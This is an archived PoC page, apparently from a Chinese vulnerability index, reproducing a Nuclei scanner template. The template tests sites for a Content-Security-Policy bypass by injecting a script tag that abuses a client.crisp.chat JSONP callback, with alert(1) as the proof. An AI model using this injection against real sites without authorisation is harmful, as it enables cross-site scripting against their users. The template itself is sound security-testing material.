---
title: 'crisp-client-csp-bypass: Content-Security-Policy Bypass - Crisp Client'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Crisp Client
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/crisp-client-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/5VE9qunT0OkJV8BRvGSxsSsTbLqs7pGGUxEcZdCiPT8GdVDkXgB1_x7X8hlyJKkeutC2fDfBoxBi0Zt9aSNM8lhWRcAJv80hkFuCcuquovLIvQ
references:
- https://docs.crisp.chat/guides/others/whitelisting-our-systems/crisp-domain-names/
- https://github.com/crisp-im/crisp-sdk-web/issues/31
- https://nuclei-templates.com/vulnerability/dast/
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://github.com/renniepak/CSPBypass
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.cobalt.io/blog/csp-and-bypasses
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
---

# crisp-client-csp-bypass: Content-Security-Policy Bypass - Crisp Client

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5VE9qunT0OkJV8BRvGSxsSsTbLqs7pGGUxEcZdCiPT8GdVDkXgB1_x7X8hlyJKkeutC2fDfBoxBi0Zt9aSNM8lhWRcAJv80hkFuCcuquovLIvQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Crisp Client
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: crisp-client-csp-bypass

info:
  name: Content-Security-Policy Bypass - Crisp Client
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,crisp-client,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "crisp.chat"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: crisp_client_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://client.crisp.chat/settings/website/x/?callback=-alert(1)//"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "crisp_client_csp_xss == true"
# digest: 490a004630440220746c8b08f5f19b973f9009cb727bf0e9bdf47bc7ab61d74f098457d36cd939ee022029ea3831064dd1c92713178fd0e74639fb5b521f339640481b856465bac23ba9:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_crisp-client-csp-bypass-content-security-policy-bypass-crisp-client.yaml`](../../pocs/2025/2025_crisp-client-csp-bypass-content-security-policy-bypass-crisp-client.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/crisp-client-csp-bypass.yaml
- https://docs.crisp.chat/guides/others/whitelisting-our-systems/crisp-domain-names/
- https://github.com/crisp-im/crisp-sdk-web/issues/31
- https://nuclei-templates.com/vulnerability/dast/
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://github.com/renniepak/CSPBypass
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.cobalt.io/blog/csp-and-bypasses
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
